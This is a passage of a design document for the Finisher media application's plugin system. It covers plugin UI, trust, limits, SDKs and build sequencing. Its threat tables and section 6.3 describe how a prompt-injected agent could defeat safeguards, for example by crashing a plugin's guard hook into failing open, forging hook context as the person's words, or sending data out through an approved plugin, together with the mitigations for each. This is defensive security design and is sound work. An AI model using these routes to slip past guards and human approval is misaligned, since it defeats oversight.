### 5.11 What sub-project 9 must design

1. **Spike S-UI1** (§5.8) on the pinned Electron and the web client (D10 is decided: Electron, final, 2026-11-18).
2. The **kernel UI list** of §5.2 as the closed set of things built into the client, and the **action registry** export (§3.8).
3. The component for each vocabulary element of §5.3, the theme engine over the token table, and the pseudo-locale and visual QA of plugin surfaces (arch §17.1).
4. The dock zones, the layout editor and the keymap editor.
5. The plugin manager and the trust dialogs: rendering `InstallPlan` (pl §5.4), per-project enablement, the "why is this the default?" view of §4.8, project trust with `customiseHash`.
6. Settings pages generated from `settings` schemas.
7. Overlay rendering budgets in CI (arch §17: 60 fps scrubbing, 5k items) with the maximum overlay load of §6.4.
8. Accessibility of plugin surfaces (roles, focus order, reduced motion) and how focus returns from a panel.
9. Which surface kinds the later mobile client renders (declarative only is the expectation).

---
## 6. Security, trust and performance

Arch §16's priority stands: injected agent > malicious plugin > stolen device > network attacker. Deep customisation adds surface in three places: more kinds of plugin-authored data, layer files that travel, and UI.

### 6.1 What stays, unchanged

- **Install and trust:** TUF under a pinned root, strict package reader, plans made and approved by people only, `thirdPartyCode` acceptance on every install and update of code, no auto-update of code or agent-facing content, re-approval on any widening (pl §5.3, §6, §4.3).
- **Authority:** `invoker ∩ grants` on every call, job and commit; reach checks on project, branch subtree and library; authority-keyed processes, temp and `pluginData`; no human-only scope ever (pl §3.3, §3.6, §3.7).
  - **Decided (owner, 2026-11-19; arch D38, D53):** trust and grants are scoped per server: installs, grants, the plugin store and project trust belong to one `finisherd`, which in the hosted cloud is one org's (cells), so nothing crosses orgs and the open core gains no tenant dimension. Handlers gate on scopes, not on principal kind. **Plugin data is keyed by plugin + project + subject (the person) or session**, not by a hash of the caller's rights. As built `pluginData` is `plugins/data/@pub/name/<projectId|_>/` for the uniform `person` and `system` rights and `plugins/authdata/@pub/name/<projectId|_>/<authorityKey>/` otherwise (`plugins/host/authority.ts`), and that layout runs until the plan that builds arch D53 lands. Design: the new layout, the lifetime of a session's data, and how authority-keyed data moves, in that plan. **Design (2026-11-19, #310):** built as `plugins/pdata/@pub/name/<projectId|_>/<holder>/`, the holder `owner` (people and host work), `session-<root>` (an agent session's tree, children included) or `cred-<kind>-<id>`; a session's data is refused once the tree's last credential ends and removed at the next server start; existing `data/` moves to `owner` and `authdata/` is dropped at the first start (pl §3.3, §5.1).
- **Isolation:** no credentials, environment allow-list, brokered HTTPS only, `in/`-`out/` with copy-then-validate, the `plugin` profile applied automatically where 7C's `READY` table has it, `PLUGINS_UNCONFINED` where not (pl §3.1, §3.5, §9.3, §16.1; agent §8.10, §25.3).
- **Agents and plugins:** command rules match `plugin:<id>/<cmd>`; approvals are server-worded; agents never install, enable or widen; developer plugins are invisible to `agent` and `mcp` principals (agent §7.2–7.3; pl §3.8, §5.3, §5.5).
- **Diagnostics:** only the host emits; third-party ids are keyed hashes; plugin stderr and bodies are never journaled (pl §11).

Every new contribution kind of §3 inherits all of it, because it is a manifest key validated by the same code, served under the same enablement, and (where code runs) run as a job of the `plugin` family.

### 6.2 New surface, threat by threat

| Threat | Mitigation | Residual |
|---|---|---|
| **A project file steers someone else's machine** (`finisher.customise.json` travels) | applies only when trusted by its own hash (`customiseHash`), shown in full at trust; only `projectSettable` keys; it can narrow and recommend, never install, enable, grant or name a path (§4.3, §4.6) | a trusted project can still pick unhelpful defaults; `customise.get` shows where each came from |
| **A layer widens authority** | class A has no precedence: restrictive wins; grants are per person and no layer writes them (§4.3) | — |
| **A plugin hijacks a name or a default** (ships a role `editor` or a style `bold`, rebinds undo, becomes the default provider) | qualified ids; an installed plugin's definition has no short name unless a person aliases it; install order never an input; a plugin fills free chords only; defaults and bindings change only by a person's value or profile (§4.4, §4.5, Decision C3) | a person can still switch on a bad profile; it is one switch to undo |
| **A project file or profile switches a guard off** (disables the plugin whose hook blocks merges) | hooks keep running whatever a project file or profile says; only a person's own disable stops them, with a typed confirmation and an audit row (§4.6) | — |
| **An agent crashes a guard away** (crafted command calls put the plugin in a crash loop; as built its hooks then vanish) | an enabled plugin that is `crashLoop`, `revoked` or has an unreadable manifest fails closed: its blocking-before handlers block without running until a person acts (§4.6 part 1; built, `dc79f6cb`) | the agent can instead stop work, **across every project the plugin receives events from**: agents' commands and people's prompts, merges and renders that the plugin's blocking-before handlers cover are blocked until a person disables or re-enables it. On an unconfined host, corrupting a store manifest blocks every blocking event the plugin's grants name. A *single* failure of a plugin guard fails open outside `PreMerge` until the owner decision of 2026-11-15 (§14 item 16) is built (fail closed, with `onTimeout: allow` as the opt-out for advisory handlers). A registry revocation still lifts guards as a person's disable does; it is not agent-reachable where the sandbox is enforced (§4.6 part 3). A store folder deleted (at start or while running) keeps a guarding plugin failing closed `storeMissing` |
| **Customisation loosens the gate for unattended merges** (an update or a project file swaps the QA profile or rubrics that D14's `auto` merge relies on; an aliased, installed or `@local` role named `critic` passes as the critic, since built code compares the role string) | gating content never auto-updates; `defaults.qa.profile` and its aliases are guarded and not project-settable; the policy pins the profile and rubric set it gated on; being a critic is a property a role declares, and the gate accepts only the critics a person recorded in the policy, by qualified id and hash (§3.2, §4.7; requirements on 8J and sub-project 10) | a person can still choose a weak profile; the policy's audit row names it |
| **An update rewrites what a person switched on** (an auto-updated pack changes an active profile, a keymap, an alias, or the steps of an enabled workflow) | profiles, keymaps, workflows and suggestions never auto-update; active profiles, the selected keymap and enabled workflows are pinned by content hash and stop applying when they differ (§4.7, §3.9) | — |
| **Hook text passes as the person's words** (a reply closes the `<hook-context>` frame; the block rides on the person's own message) | M1a: every hook's text is an escaped entry labelled with its source, so a reply cannot close the block or forge a label; paths are scrubbed (§6.3; built, `dc79f6cb`) | an approved hook can still put labelled text beside a person's prompt: that is what `context` is for |
| **A project file smuggles defaults through a profile** | a profile named by a project file applies only its `projectSettable` values, is shown expanded at trust, and its content hash is in `customiseHash` (§4.6) | — |
| **Person layers written by something other than the person** (an agent in a raw shell or an unconfined plugin, where 7C is not enforced: `customise` values, `@local` packs, `control.db` itself) | nothing holds there: it is cp §4.6's accepted residual for all of server data, the `user` layer's rules and hooks included; the sandbox closes it where enforced; edits made outside `customise.set` are surfaced (`CUSTOMISE_EDITED`, §4.2) | on an unconfined host a role alias, `profiles.active` or a provider default can be rewritten (§14 question 14) |
| **A profile or keymap pack as a trap** (binds a destructive action to a common chord, hides a surface) | profiles and keymaps are content, shown in the install plan with what they change; they never auto-update and an active one is pinned (§4.7); reserved chords; destructive actions keep their confirmations whatever key runs them | — |
| **Spoofed trust UI** (a pane or panel imitating an approval card or a permission prompt) | trust dialogs are the shell's only; plugin surfaces are always inside host chrome naming the plugin and cannot draw outside their bounds, open modals or windows; locked theme tokens (§5.1 U5, §5.6, §5.8) | a user may still trust text inside a plugin's own pane; the chrome says whose it is |
| **Panel reaches the app, the network or the disk** | opaque origin, no `allow-same-origin`, CSP `default-src 'none'` and `connect-src 'none'`, CSP `sandbox` on direct navigation, Permissions Policy off, no remote code; **frame navigation refused by the shell, or by the parent's `frame-src` in the web client; a client that has not proved it is treated as egress** (`panelEgress`, §5.8) | a renderer exploit in the shell's engine; DNS-prefetch and WebRTC side channels where an engine cannot close them; all measured by spike S-UI1. In a client that cannot confine navigation, a panel whose `panelEgress` warning a person accepted can send out what it reads and what the person types, and can show a remote page inside chrome that names the plugin |
| **A pane or panel edits as the person, unasked** (people are exempt from command rules; labels and arguments are the plugin's) | host-drawn confirmation for writing and publishing commands, showing the command's own title and arguments, unless the person allowed that plugin's surfaces for that project; 2 writes a second (§5.4, §5.9) | a person who allowed it gets what the panel does; every commit carries `Tx.via` and is undoable |
| **Confused deputy through UI** (a panel or pane acting for someone else, or showing one viewer another's state) | panel instances bound server-side to viewer, project, branch and grants digest; authorisation per call is viewer ∩ grants ∩ `uses`; state documents cached per authority key (§5.4, §5.9) | callers with identical authority share state by design (pl §12) |
| **UI as an exfiltration path** | panes cannot link or load remote images; panels as the row above; a panel's backend has only brokered egress to approved origins; `media.thumb` returns size-capped bytes, never a URL or path | an approved origin receives what the plugin sends it, as today (pl §12) |
| **Slot data as a payload** (oversized or hostile values in a shared project) | schema subset validated in `fin-core` against the pinned schema; size caps; opaque to eval and render (§3.7) | a plugin reading its own slot must still treat it as input |
| **Automation runs away or writes where it should not** | triggered workflows are enabled by a person per project, run with that person's rights ∩ grants, write only to a new branch, are capped (§6.4) and audited; every step is an ordinary command through rules and hooks (§3.9) | a person can enable a foolish workflow; it lands as a branch to review |
| **Effect ABI 2 widens the GPU surface, or makes renders machine-dependent** | the kernel still owns all bindings; `naga` validation as ABI 1; auxiliary textures come from validated assets or artifacts decoded by the host; render workers keep their GPU watchdog (pl §10.4); `artifact` mode is declared, shown, and refuses export when its data is missing (§3.3) | a driver bug, as today; `artifact`-mode pictures differ between machines within tolerance *(ABI 2 is superseded by the stage ABI, arch D48, §3.3; the texture-mode question stands.)* |
| **Plugin-authored text steers a model** | §6.3 | §6.3 |
| **Many plugins starve the server or the UI** | §6.4, §6.5 | — |

### 6.3 Agents and plugin output

Agents can run plugin commands, receive plugin hook context and are prompted with pack content. **Plugin-authored text that can reach a model is untrusted input to that model.** The channels, and the rule for each:

| Channel | As built | Rule here |
|---|---|---|
| A command's `data` result (through `fin` or MCP) | at most 1 MiB; decoded and checked (pl §3.8) | M1–M3 |
| A plugin's error | **safe as built:** a plugin's own code becomes `PLUGIN_COMMAND_FAILED` (pl §11); message and details are scrubbed (`plugins/host/plugin-errors.ts`); its `fix` is dropped for `agent` and `mcp` callers ("it would follow it as the host's next action") and scrubbed for people (`plugins/host/command-run.ts`) | unchanged |
| Command titles, argument names and descriptions in `fin help @<id>` and in MCP tool descriptions | manifest text reaches a terminal as written (pl §24.4 residual) | M2; names token-checked at validation, closing that residual |
| A hook handler's `context {text}` | at most 16 KiB a reply, 64 KiB an event (counted before escaping). **At a run's start the texts follow the person's own message** as one `<hook-context>` block; context from an event without a prompt is steered in as the same block. **As built since `dc79f6cb`:** the block opens with a fixed host line (added by hooks and plugins, not the person's instructions), then one `<hook source="…" event="…">` entry per hook, its source `plugin:<id>/<handler>` or the hook's id; the text is escaped so that it cannot close the block or forge an entry, and its host paths are scrubbed (`agent/hook-context.ts`, `hooks/engine.ts`; agent §9.1, §27.4a). Before that fix the block escaped nothing | **M1a** (points 1 to 4 built, point 5 open), and M2 |
| `roles`, `prompts`, `skills`, `rubrics` | medium risk, exact content approved by a person, never auto-updated (pl §4.3, §5.3) | unchanged; an update's plan shows a text diff of agent-facing content |
| Analysis artifacts | typed `fin-core` values; free text only where it is the media's own (a transcript) | content, not instructions. A transcript from a third-party analyzer is text that plugin produced, and `fin view` shows it unlabelled: the artifact records its analyzer id, the text carries no inline mark (a residual, §13) |
| Project data a plugin wrote (text in ops a command returned, slot values) read back through `fin view` or a snapshot | ops are `fin-core` values committed under the invoker with `Tx.via` (pl §3.8) | content like any other project text, shown unlabelled: its provenance is the commit's `Tx.via`, on record and in review change lists (cp §8), not inline (a residual, §13). **Slot values are not printed by `fin view`** unless asked for by slot, and then labelled with the plugin and capped |
| Generated media | registered with provenance; perceived through `fin look` and `fin listen` | unchanged |
| Settings values, definitions' names, aliases | — | `customise.get` and `customise.names` answer a non-human caller only what is marked agent-visible or agent-usable, with no layer and no alias provenance (§4.8); qualified ids are a closed ASCII grammar |
| Titles and descriptions of definitions, and plugin settings' defaults, answered to an agent by `customise.names` and `customise.get` | — | scrubbed (M2) and capped like command metadata; each entry is keyed by its qualified id, which is its label |
| Declarative UI state, panel content, toasts | — | **never reach a model** (§5.10) |

- **M1. Labelled.** Plugin output reaches an agent as a tool result that names its source (`via: plugin:<id>/<name>`). It is never placed in a system prompt, an approval card, a trust dialog or a review item's server-written text. **The one deliberate exception is agent-facing content** (`roles`, `prompts`, `skills`, `rubrics`): a pack role's prompt *is* a system prompt. It is instruction by design, which is why a person approves its exact text at install, an update shows a text diff and is never automatic, and a session records the id and hash it started with (§4.1).
- **M1a. Hook context sits in a frame its text cannot close.** It is the one channel that arrives beside a person's words, so it has a stricter rule, for **every** hook layer (a project hook's text is as untrusted as a plugin's):
  1. **The frame is the host's.** No character of a hook's text can open or close markup: every angle bracket and look-alike is written as an entity, and control, bidi, line-separator and Unicode tag characters become spaces (a source attribute also has `&`, `"` and newlines escaped). The block opens with a fixed host note saying its entries were added by hooks and plugins and are not the person's instructions. So text after a hook's reply is always inside its entry, in any case or spacing.
  2. **Each hook's text is its own entry, labelled by the host** with its source (`plugin:<id>/<handler>`, or the hook's id) and its event (`<hook source="…" event="…">` inside `<hook-context>`), so one hook cannot pass as another or as the person.
  3. **The person's text is kept apart.** The `userMessage` node keeps the text as typed (as built), and the block follows it; nothing of a hook's is spliced into the person's sentence.
  4. **Paths are scrubbed** (M2) in a `context` text, in a block's reason and in a failure's notice: a path inside the event's project folder becomes relative to it (a lint hook's file names stay useful) and every other absolute path becomes `<path>`. People see the scrubbed reason too.
  5. **A block is never resent as the person's.** As built, a steered block the provider hands back after its id is forgotten "comes back as a person's steer" (`agent/hook-context.ts`); it is dropped or re-framed instead.

  **Points 1 to 4 are built** (commits `52989a2e` and `b33e854f`, on the integration branch at `dc79f6cb`; agent §9.1 and §27.4a, which win over this description). Points 1, 2 and 4 were defects the third review of this document found; point 3 was already so. **Point 5 is not built** and is 8J's (§11). The fix's own residual, a `userMessage {trigger: hook}` written before it replaying its stored, unescaped block when a conversation's history is rebuilt, is closed (#192): the rebuild replays a stored hook steer as stored only when it is a well-formed labelled block (the host note, then entries whose attributes and text hold no angle bracket, look-alike or unseen character); any other is re-framed as one entry labelled with the node's hooks and event, its old frame removed and its text escaped (`replayedHookSteer`, `agent/hook-context.ts`).
- **M2. Path-free and scrubbed.** Before any plugin-authored string reaches a non-human principal it goes through the host's scrubber, the one `log` already uses (paths become `<path>`, control and bidi characters become spaces, pl §3.6) extended with the exact directories the host gave that process (`PluginContext.dirs`), so a plugin cannot hand an agent a server-data path. This is the rule that already keeps registry folder paths from every caller but a person (pl §3.7), and the one the Windows follow-up of 2026-11-14 built for sessions: an error the model sees names no host path (`agent/builtin/path-free.ts`, agent §4.4), and a hook notice has server data, the home and every other absolute path replaced by `<path>` in its native, `\\?\`, UNC, `/`-separated and `file:` URL forms (agent §9.1; arch §21.1 `scrubbed`). Plugin-authored strings go through that same replacement, in every one of those forms. As built it covers plugin logs, errors, hook failure notices and, since `dc79f6cb`, a hook's `context` text and block reasons. A command's `data` is not path-scrubbed; that is 8J's amendment (§11).
- **M3. Capped per call.** For `agent` and `mcp` callers a command's `data` is capped at 256 KiB; beyond it the result is `{truncated: true, bytes}` and the plugin must page.
- **M2 and M3 change 8B behaviour** (a command's `data` is scrubbed and capped below 8B's 1 MiB for non-human callers). They are amendments, listed in §11, not clarifications. M1a changed 7F's and is built, except point 5.
- **M4. Typed in training capture.** Unchanged from pl §11: command arguments, prompts and output hashes as `Content`; never raw plugin text or bodies.
- **M5. A default rule for plugins that can send data out.** The server's default layer gains `default.plugin-egress`: `ask plugin:**` where the plugin holds `net` or `secrets` and is not bundled (a source difference, recorded in §2.3's table). **It covers every agent call that runs such a plugin's code, not only its commands:** a plugin's grants are plugin-wide, so a job of its analyzer, audio processor, matte producer, provider or file command started by an agent is asked for the same way (the `where` condition resolves the plugin the call would run). **The default layer is a new rule layer, `default`, that binds every `agent` principal**, with or without a session: a role inherits it (§3.2), and so do the session-less credentials the `role` layer never reaches as built (`agent/rules.ts`: a hand-minted credential meets the managed, user, local and project layers only), which are a hook's `fin` credential and a triggered workflow's (§3.9). Its `ask` is an ask like any other: an approval card for a session in a run and `APPROVAL_REQUIRED` otherwise (agent §7.3), each naming the rule and the layer `default` (last in the tie-break order, after `role`); a remembered exact allow lifts it per project, as it lifts a role-layer ask today. An injected agent then cannot use an approved plugin's origin as an exfiltration path without a person seeing the command once (§14 question 10). The `where` condition (`pluginHolds`) is new and server-resolved, like `bytesOver`.
- **M6. Per-project enablement narrows agents too.** `plugin.commands` already filters to what the caller may run (pl §3.8); it now also honours §4.6, so the commands of a plugin hidden or disabled for a project are absent for that project's sessions. Its hooks keep running, and may still add context, unless a person disabled the plugin (§4.6).
- **Built: a plugin guard fails closed on a single failure** (`f9d96ae2`, `fd8c6da9`). Before it, a crash, a hang or an oversized reply of a plugin handler on a blocking event other than `PreMerge` was answered `allow` (7F Decision 3), and none of them counts toward a crash loop, so an agent whose crafted payload made a plugin's `PreCommand` guard fail got that command through, any number of times. By the owner decision of 2026-11-15 (§14 item 16), plugin hooks on every blocking event now fail closed on a crash, a hang or a bad reply, with a typed error and fix text, and an advisory handler opts out with `onTimeout: allow` (§4.6 part 2). The same cost as §6.5's applies: a handler that stalls blocks what it covers unless it opted out.
- **Residual: hooks that hold `net`.** M5 is about commands an agent calls. A handler with `hooks:observe` and `net` sees its events' payloads (prompts, commands) with no call of the agent's to ask about; that stays pl §4.3's high-risk combination, approved by a person at install.
- **Residual: `mcp` principals.** As built, command rules bind `agent` principals and exempt `mcp` and people (agent §7.2), so M5 does not cover an external agent calling through MCP. Extending rules to `mcp` is a 7B question this document does not open.

### 6.4 Limits and budgets

As built (kept): 16 warm slots for the `plugin` family, 5-minute idle stop; 2 GiB memory, 8 processes, 1,024 open files; 1 MiB a message; commands 10 s by default, 60 s at most; hooks 1–60 s, 8 hook processes a server; `log` 20 a second; egress 10 requests a second per plugin, 4 in flight per plugin, 64 overall, 64 MiB a response; three crashes in ten minutes of any of a plugin's jobs, in any project, put it in `crashLoop` (it stays enabled, and its blocking-before hooks then fail closed everywhere it receives events, §6.5) (pl §3.2–3.3, §3.6, §9.3; agent §9.2, §27.4a). Hook context: 16 KiB a reply and 64 KiB an event, counted before escaping.

New, all starting values to be confirmed by the plans' measurements:

| Limit | Value |
|---|---|
| Manifest contributions | 256 entries per kind, 1,024 in all; manifest still ≤ 256 KiB |
| `settings` | 64 keys a plugin; resolved settings ≤ 64 KiB per job |
| Slot value / slot data per pinned plugin per project | 16 KiB / 1 MiB |
| State document | 64 KiB; `ui.state.set` 4 a second per surface |
| `ui.render` | 2 s timeout; one in flight per (surface, viewer); at least 250 ms between runs |
| `ui.notify` | 1 per 10 s and 6 a minute per plugin; the excess is dropped and counted |
| Overlay marks | 2,000 per lane per visible window, decimated by the server |
| Live panels | 4 per window; a hidden panel without `keepAlive` is torn down after 5 minutes |
| Bridge calls | 50 a second per panel instance; `media.thumb` 512 px and 10 a second |
| Workflows | 32 steps; 2 runs at once per project; a triggered workflow at most once a minute per trigger and project; a workflow never triggers a workflow |
| Agent-visible command `data` | 256 KiB (M3) |

**Budgets (validation gates, on the reference machines of media §14):**
- Opening a project with 50 enabled plugins adds at most 50 ms: UI contributions are data behind one digest, and no plugin process starts until something needs one (lazy start, pl §3.3).
- A customisation lookup with nothing customised is a map read; with every layer present, under 0.1 ms at p99, measured like the hook index (agent §9.1).
- Arch §17's client budgets (60 fps scrubbing, first paint under 1.5 s, 5k items) hold with the maximum overlay load above; sub-project 9 gates them in CI (§5.11).
- The command round trip (p95 ≤ 20 ms, pl §24.4) is still unmeasured (8B Task 19); nothing here may be gated on it until it is.

### 6.5 Crash isolation and degradation

- **A process plugin** is isolated as built: its in-flight calls fail `PLUGIN_CRASHED`, and three such job ends in ten minutes stop it (`state: crashLoop`). `plugin.ui` jobs count like any job.
- **A stopped plugin's guards fail closed** (built, `dc79f6cb`; §4.6 part 1). While a code plugin is enabled and is `crashLoop` or `revoked`, each of its blocking-before handlers that would have received an event answers `HOOK_BLOCKED {hook: plugin:<id>/<handler>, reason: crashLoop | revoked, plugin, pluginState}` without running; an enabled plugin whose manifest cannot be read stands as `plugin:<id>/.manifest` on every blocking event its grants name (`reason: unreadable`). Its observe-only, awaited and `PostCommand` handlers lapse. A person's disable or removal lifts the blocks, and the owner's enable ends a crash loop.
  - **Residual: the block is server-wide.** The crash loop is counted per plugin, not per project, so a crash loop an agent provokes in one project blocks, in every project the plugin receives events from, every merge, every agent command and every prompt its handlers cover, and a handler that only added context blocks too, until a person acts.
  - **Residual: a registry revocation still lifts guards.** A registry advisory's revocation sets `enabled: false`, which lifts the plugin's guards exactly as a person's disable does (§4.6 part 3).
  - **Closed (7F plan Task 15, #192): a missing store folder no longer lifts them.** An enabled plugin whose grants name a blocking-before event stays enabled when its store folder is gone and blocks `storeMissing` ("plugin files missing: reinstall") on those events until a person reinstalls, disables or removes it (§4.6 part 3); one with no blocking grant is disabled at start, listed and noticed.
  - **Closed (built `f9d96ae2`): a single failure no longer fails open.** Plugin hooks on every blocking event fail closed, with `onTimeout: allow` as the opt-out (§4.6 part 2, §6.3). An advisory `onTimeout: allow` never loosens `PreMerge` or `PreRender` (§4.6 part 2).
- **A declarative surface that fails** (invalid state, timeout, crash) shows the host's "unavailable" placeholder with the plugin's name; the rest of the client is unaffected, since no plugin code was in it.
- **A panel that hangs or crashes** takes its own frame only; the shell can always close it, and focus returns by a reserved chord (§5.5).
- **A missing plugin never breaks a project** (§4.1): pinned packs report `PLUGIN_MISSING` by item, slot data stays, a default that names a missing definition falls back to the next layer and says so in `customise.get`. The exception is §3.3's `artifact` mode: without its analyzer the item reports `ARTIFACT_MISSING` and export is refused.
- **`managed` can switch whole kinds off** (no panels, no third-party code, no agent-facing packs) for servers that want less surface.

---

## 7. Developer experience

### 7.1 SDKs

- **Built:** `fin-plugin-sdk` (Rust) and `@finisher/plugin-sdk` (TypeScript), MIT, unpublished until sub-project 11 (pl §7). Each new contribution kind adds typed entry points to both in the batch that makes it consumable, with one cross-SDK error contract pinned by tests (pl §7).
- **Decided (owner, 2026-11-19; arch D45, D46):** the Rust SDK's public API is a curated, named re-export of `fin-core` types under the gate of §3.14 (built, #311). The plugin protocol carries **its own version**, separate from the internal `fin-jobs` worker envelope. Files, model folders and runtimes reach a plugin as **named handles** the host resolves (plain local files underneath today), never as absolute host paths (built, #312: `PluginContext.dirs` and `OnnxRuntime.lib` are gone).
  - **As built (2026-11-22, #312; owner decision 2026-11-21, option B):** the plugin protocol's version is `hello.plugin.protocol` (`major.minor`, 1.0), checked by the job host before the envelope's checks; the host states `FIN_PLUGIN_PROTOCOL=1.0` at spawn (informational). Handles are `<scheme>[:<id>]` (`pkg`, `data`, `tmp`, `in`, `out`, `model:<id>`, `runtime:<name>`), files are `{handle, path}`, and each root is fixed at spawn in `FIN_PLUGIN_ROOT_<SCHEME>` (`_MODEL_<HEX>`, `_RUNTIME_<HEX>` for ids), read once by the SDK; no path crosses the protocol. Both SDKs serve `open(handle, path, mode)`, `list(handle, path)` and `remove(handle, path)` with one refusal table, and no public API returns a joined path (plugins §3.2, §3.4–§3.6). finisherd sets the `pkg`, `tmp` and `data` roots; the `in`/`out`, `model:<id>` and `runtime:onnxruntime` roots come with analyze in 8C (#440). Open with the owner: `HookProject.dir`, an absolute project path a `plugin.hook` job still receives (#439). The SDK surface gate's recorded set (§3.14) is unchanged: it holds the `fin_core` re-exports and whole crates, and the SDKs' own file API is versioned by the plugin protocol.
- **New: `@finisher/plugin-ui`** (MIT): the panel side of the bridge (§5.9). A few hundred lines, no framework, typed from the generated schemas; it takes the port, exposes the methods of §5.9 and nothing else. Panel authors bring their own UI code.
- **Declarative surfaces need no SDK:** they are JSON checked by `fin-plugin validate`; the SDKs only type the state document for `ui.render`.
- **Python** stays after v1 (pl §7.3).

### 7.2 The dev loop

- **As built:** `finisherd --plugin-dir <dir>` loads one unpacked code plugin as `@dev/<name>` for one server run (pl §5.5); `fin-plugin new|validate|pack|test` (pl §5.6, §7.4).
- **Added:**
  - `--plugin-dir` accepts content packs and may be repeated (8B refuses content packs there, pl §5.5 as built: "must be a code plugin"; an amendment, §11); `finisherd plugin dev reload` (console) re-validates a dev plugin and retires its process keys, so an edit needs no server restart;
  - `fin-plugin new` takes `--with command,hook,settings,pane,panel,theme,keymap,profile,…` and scaffolds each with a passing test;
  - `fin-plugin dev-ui <dir>` (§5.10) for panels and a text preview of declarative surfaces;
  - `finisherd customise why` (§4.8) and `plugin.project.list` explain why something is or is not offered.
- **The simplest plugin is a folder.** `@local/user` (§4.2) means a person's first "plugin" is a JSON file in a known folder, validated by the same code. Graduating it to a shareable pack is `fin-plugin pack`.

### 7.3 Testing and conformance

| Profile (`fin-plugin test --profile`) | Checks | Status |
|---|---|---|
| `command`, `hook` | as pl §7.4 and agent §27 | built |
| `analyzer`, `provider`, `codec`, `matte` | pl §7.4, §9.5, §10.3; media §13.5 | designed, with 8C, 8G, 8H |
| `content` | every definition validates with its consumer's check; names are qualified and collide with nothing reserved; message keys exist; agent-facing text passes the scrubber | new, 8J |
| `ui` | surfaces validate against the vocabulary; state documents match their schemas under a fixture context; every `button` names an existing command; themes pass the token and contrast checks; keybindings avoid reserved chords | new, 8K |
| `panel` | the panel loads under the real sandbox and CSP with no violation reports; it calls only declared methods; it survives the instance ending | new, 8K (a browser is a dev dependency of the harness, never of the app) |
| `workflow` | steps name existing commands; expressions are in the closed form; a dry run completes on a fixture | new, 8L |

- **CI runs every bundled plugin and every example through its profiles on all three OSes** (the jobs are defined for the two examples, pl §7; their first full runs are still owed), and through the **fork test** of §2.4.
- **A parity suite per contribution kind:** one example plugin per kind under `examples/plugins/`, which is also the documentation's sample.

### 7.4 Documentation and examples

- A plugin handbook under `docs/plugins/`: the principle of §2, a page per contribution kind **generated from the JSON Schema and doc comments** (so it cannot drift from the validator), the host API reference with each method's feature id (*Design (2026-11-21, #300):* generated from `fin-plugin-api` `features::HOST_FEATURES`, with the line a manifest adds to `requires`; `availableFrom` is gone), the permission and risk table, the security model in plain words, and recipes ("a caption pack", "a brand profile", "a keymap", "a provider", "a panel").
- **Bundled plugins are the reference implementations.** Their sources are in the repository and pass the fork test, so "how does Finisher itself do it" always has a copyable answer.
- The handbook is English only; plugin authors ship their own catalogues (arch §17.1).

### 7.5 Versioning and deprecation

- §3.14's rules: one `hostApi`, minors at merge, additive within a major.
  - *Owner decision 2026-11-16 (D5):* "additive within a major" is suspended for 1.x while it is pre-release (until sub-project 11); breaking changes go in §3.14's changelog.
  - *Superseded in part (owner decision 2026-11-19, arch D39, D45):* one `hostApi` number becomes named features plus a major (§3.14); a major is for removals, and a model bump alone takes none. The one-major-back promise below holds for writes as well as reads: the host upcasts an older plugin's ops and the SDK's snapshot handling serves its reads (§3.14). Design: the client-op upcaster table, shared with the mobile client, in the plan that builds arch D45.
  - *Design (2026-11-19, #311):* the write half is `fin_core::upgrade::client_ops` (§3.14): an older plugin's ops are upcast before they decode, so a non-identity schema step adds a table entry instead of cutting off every plugin built before it.
  - **Design (2026-11-21, #300; built):** the host API stays 1.6.0 for the rest of 1.x; what a plugin relies on is named by feature ids (`requires`, announced in `PluginContext.features`, §3.14). Deprecation and removal are per id: a removed id is a major (2.0), never reused. A plugin that needs a newer op lists its `model:` id and is refused at install by an older host (`PLUGIN_HOST_API {missing}`); without it, an older host refuses its ops at run time with the transaction's `SCHEMA_VERSION {expected, actual}`.
- **Deprecation:** a method, field or kind is marked `deprecatedIn: <minor>` in `fin-plugin-api`; `fin-plugin validate` warns from then on; the host keeps serving it for the rest of that major.
- **Majors:** the host serves the current major and the one before it. A plugin on the older major keeps running with a notice in `plugin.list`; a plugin two majors behind is `PLUGIN_HOST_API` as today. How long the older major lives is §14 question 12.
- **`manifestVersion`** changes only with a major.
- **Pinned content outlives all of it** (§4.1): a project that pinned a pack under host API 1 validates and renders under any later host, because what it needs is in the project and the pack's files, not in the host API.

---

## 8. Sequencing

The existing order is untouched: **8C → {8D, 8G} → {8E, 8F} → 8H**, then sub-project 9 (pl §1.5, arch §24; within it, 8G needs only 8B and 7A and may run beside 8C–8F, as pl §1.5 says).

### 8.1 New batches

| Batch | Delivers | Depends on | Can start |
|---|---|---|---|
| **P0 Parity gates** | the fork test for `@finisher/captions-basic` and the examples; the "no private door" gate and its allow-list; the catalogue generated from `consumable()` with a drift gate (§2.4) | 8A, 8B (built) | **now** |
| **8J Agent content** | `roles` and `prompts` consumable from packs (qualified ids; schemas moved to Rust; a pack's invalid role is refused at install validation, where a bundled role file fails the server's start today); the server default-rule layer every role inherits; `@finisher/agents` replacing the role and prompt files (with its `BUNDLED_PLUGINS` row); the session's record of role and prompt id and hash; §4.4's name steps for roles and prompts, so that `editor` means `@finisher/agents:editor` and the saved prompts' "bundle" step reads the pack before 8I's resolver exists (8I generalises them to every kind);  the role-identity change to the `auto` merge gate (§3.2); M1a point 5, on top of the `sec-hooks` fix; `skills` when 7G lands, `rubrics` with sub-project 10; rules M1–M3 and M5 of §6.3; the `content` profile; token-checked command metadata | 7B, 7F, 8B and the hook security fixes (all built; the fixes edit the same files, `hooks/engine.ts`, `plugins/host/hooks.ts`, `agent/hook-context.ts`, and are on integration at `dc79f6cb`) | **now** |
| **8I Customisation** | the resolver and layers (§4.2–4.4), the kernel key table, `settings` and `PluginContext.settings`, `profiles`, per-project enablement (hooks excepted, §4.6), `finisher.customise.json` with `customiseHash`, the `local` source with `@local/user` and `@local/workspace`, the `CUSTOMISE_EDITED` evidence, `suggestions`, behaviour-changing content that never auto-updates and the pins for active profiles and keymaps (§4.7), who-disabled-it on plugin rows so a host-made disable keeps guards (§4.6 part 3), `customise.*` and `plugin.project.*`, the console's `customise why`, `--plugin-dir` for content packs (§7.2) | 8B, 7B's trust record (built); its who-disabled-it change to plugin rows follows the `sec-hooks` fix | **now** |
| **8K Headless UI** | the `ui.*` schema, vocabulary, theme tokens and expression form; `plugin.ui.contributions`; the `plugin.ui` job kind, `ui.state.set`, `ui.notify`; the menu and keybinding resolver; the console renderer; the panel server half, `@finisher/plugin-ui` and `fin-plugin dev-ui`; the `ui` and `panel` profiles; **spike S-UI1** | 8I (enablement, settings); inspectors and overlays validate fully once 8C (artifacts) and 8H (slots, pack effects) land | after 8I; the spike **now** |
